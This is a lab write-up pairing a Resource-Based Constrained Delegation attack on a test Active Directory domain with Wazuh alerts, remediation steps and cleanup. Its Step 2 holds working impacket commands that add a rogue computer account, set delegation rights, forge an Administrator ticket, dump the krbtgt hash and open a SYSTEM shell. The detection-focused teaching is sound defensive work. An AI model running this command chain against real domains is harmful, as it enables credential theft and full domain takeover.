# Lab 19 — Resource-Based Constrained Delegation (RBCD) Attack & Wazuh Detection

## Overview
Unlike Unconstrained (Lab 16) and Constrained Delegation (Lab 17), **Resource-Based Constrained Delegation (RBCD)** shifts trust to the target resource itself. If a low-privilege user (`rbcd.user`) has `WriteProperty` or `GenericWrite` permissions over a computer object (`WIN-SOCLAB$`), they can:
1. Create a rogue machine account (`EVIL-PC$`) using the default `ms-DS-MachineAccountQuota = 10`.
2. Write `EVIL-PC$` into the target's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute.
3. Abuse `S4U2Self` + `S4U2Proxy` to impersonate `Administrator` and gain **DCSync** + **`NT AUTHORITY\SYSTEM`** shell access.....

---

## MITRE ATT&CK Mapping
| Tactic | Technique | ID |
|---|---|---|
| Persistence / Account Manipulation | Create Account: Domain Account / Machine Account | `T1136.002` |
| Privilege Escalation | Account Manipulation (`msDS-AllowedToActOnBehalfOfOtherIdentity`) | `T1098` |
| Credential Access | Steal or Forge Kerberos Tickets / DCSync | `T1558` / `T1003.006` |
| Lateral Movement | Use Alternate Authentication Material | `T1550.003` |

---

## Lab Environment
- **Domain Controller (Target):** `WIN-SOCLAB.soclab.local` (`192.168.100.146`)
- **Attacker & Wazuh SIEM:** Kali Linux (`192.168.100.50`, `single-node-wazuh.manager-1`)
- **Compromised Low-Priv Account:** `rbcd.user@soclab.local`

---

## Step 1: Target Setup (`WIN-SOCLAB`)

### 1.1 Create `rbcd.user` & Target Computer Object (`RBCD-SRV01$`)
```powershell
New-ADUser -Name "rbcd.user" -SamAccountName "rbcd.user" -UserPrincipalName "rbcd.user@soclab.local" -AccountPassword (ConvertTo-SecureString "[REDACTED]" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true
New-ADComputer -Name "RBCD-SRV01" -SamAccountName "RBCD-SRV01$" -DNSHostName "RBCD-SRV01.soclab.local" -Enabled $true
Set-ADComputer -Identity "RBCD-SRV01" -ServicePrincipalNames @{Add="cifs/RBCD-SRV01.soclab.local"}
```
![Create rbcd.user and RBCD-SRV01](screenshots/Screenshot_3.png)

Wazuh immediately flags the off-hours user creation (`100109`) and computer account creation (`60121` / Event `4741`):
![Wazuh 100109 alert](screenshots/a.png)
![Wazuh 100109 rbcd.user](screenshots/Screenshot_1.png)
![Wazuh 100109 details](screenshots/Screenshot_2.png)
![Wazuh 4741 RBCD-SRV01 details 1](screenshots/Screenshot_4.png)
![Wazuh 4741 RBCD-SRV01 details 2](screenshots/Screenshot_5.png)
![Wazuh 60121 alert](screenshots/Screenshot_6.png)

### 1.2 Grant `WriteProperty` ACL & Enable Directory Service Changes Auditing
```powershell
Import-Module ActiveDirectory
$user = New-Object System.Security.Principal.NTAccount("SOCLAB\rbcd.user")
$dn = (Get-ADComputer "RBCD-SRV01").DistinguishedName
$acl = Get-Acl "AD:$dn"
$rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($user, "WriteProperty", "Allow")
$acl.AddAccessRule($rule)
Set-Acl "AD:$dn" $acl

auditpol /set /subcategory:"Directory Service Changes" /success:enable /failure:enable
```
![Grant WriteProperty on RBCD-SRV01](screenshots/Screenshot_7.png)
![Enable Directory Service Changes auditing](screenshots/Screenshot_8.png)

For live shell & DCSync verification, `WriteProperty` was also granted on `WIN-SOCLAB$`:
![Grant WriteProperty on WIN-SOCLAB](screenshots/Screenshot_12.png)

---

## Step 2: RBCD Exploitation from Kali Linux (`192.168.100.50`)

### 2.1 Create Rogue Machine Account (`EVIL-PC$`)
```bash
impacket-addcomputer -computer-name 'EVIL-PC$' -computer-pass '[REDACTED]' -dc-ip 192.168.100.146 'soclab.local/rbcd.user:[REDACTED]'
```
![Add rogue computer EVIL-PC$](screenshots/Screenshot_9.png)
![Wazuh 60121 EVIL-PC$](screenshots/Screenshot_10.png)

### 2.2 Write `EVIL-PC$` into `msDS-AllowedToActOnBehalfOfOtherIdentity`
```bash
impacket-rbcd -delegate-from 'EVIL-PC$' -delegate-to 'RBCD-SRV01$' -action write -dc-ip 192.168.100.146 'soclab.local/rbcd.user:[REDACTED]'
impacket-rbcd -delegate-from 'EVIL-PC$' -delegate-to 'WIN-SOCLAB$' -action write -dc-ip 192.168.100.146 'soclab.local/rbcd.user:[REDACTED]'
```
![Configure RBCD on RBCD-SRV01$](screenshots/Screenshot_11.png)
![Configure RBCD on WIN-SOCLAB$](screenshots/Screenshot_13.png)

### 2.3 Forge Admin Ticket (`S4U2Self` + `S4U2Proxy`), DCSync & `SYSTEM` Shell
```bash
impacket-getST -spn 'cifs/WIN-SOCLAB.soclab.local' -impersonate 'Administrator' -dc-ip 192.168.100.146 'soclab.local/EVIL-PC$:[REDACTED]'
export KRB5CCNAME=Administrator@cifs_WIN-SOCLAB.soclab.local@SOCLAB.LOCAL.ccache

impacket-secretsdump -k -no-pass -dc-ip 192.168.100.146 WIN-SOCLAB.soclab.local -just-dc-user krbtgt
impacket-smbexec -k -no-pass -dc-ip 192.168.100.146 WIN-SOCLAB.soclab.local
```
![Forged ticket, DCSync krbtgt and SYSTEM shell](screenshots/Screenshot_16.png)

---

## Step 3: Wazuh SIEM Detection Results

- **`100115`** — Off-hours logon by `rbcd.user` from `192.168.100.50`
- **`100140`** — RBCD Prep: Computer account created (`EVIL-PC$`) by `rbcd.user` (Event `4741`)
- **`100117`** — Kerberos TGT requested by `EVIL-PC$` (Event `4768`)
- **`100102`** — RC4-encrypted TGS requested via `S4U2Proxy` (Event `4769`)
- **`100113`** — High-privilege `Administrator` logon from `192.168.100.50`
- **`100123`** — Critical DCSync Attack Detected (Event `4662`)

![Wazuh 100115 rbcd.user logon](screenshots/Screenshot_14.png)
![Wazuh full RBCD attack chain alerts](screenshots/Screenshot_15.png)
![Wazuh 100140 RBCD Prep alert](screenshots/Screenshot_17.png)
![Wazuh 100140 details](screenshots/Screenshot_18.png)
![Wazuh 100140 document view](screenshots/Screenshot_19.png)

---

## Step 4: Remediation & Hardening
1. **Restrict Machine Account Creation:** Set `ms-DS-MachineAccountQuota` to `0` at the domain level so non-IT users cannot create rogue computer accounts (`EVIL-PC$`).
2. **Audit `WriteProperty` / `GenericWrite` ACLs:** Regularly review AD computer object permissions (especially on DCs and Tier-0 servers) using BloodHound and remove unnecessary write rights.
3. **Protect High-Value Accounts:** Add administrative accounts to the **Protected Users** security group or enable *"Account is sensitive and cannot be delegated"* to block `S4U2Proxy` impersonation.

---

## Key Blue Team Takeaways
- **Correlate the Full Chain:** Event `4741` (non-admin creating a computer account) is an early-warning signal (`Rule 100140`). When followed by `4768` (`EVIL-PC$`), `4769` (`0x17` S4U2Proxy), and `4662` (DCSync), it confirms an active RBCD compromise.
- **Cleanup:**
```powershell
Remove-ADUser -Identity "rbcd.user" -Confirm:$false
Remove-ADComputer -Identity "RBCD-SRV01" -Confirm:$false
Remove-ADComputer -Identity "EVIL-PC" -Confirm:$false
Set-ADComputer -Identity "WIN-SOCLAB" -Clear "msDS-AllowedToActOnBehalfOfOtherIdentity"
```
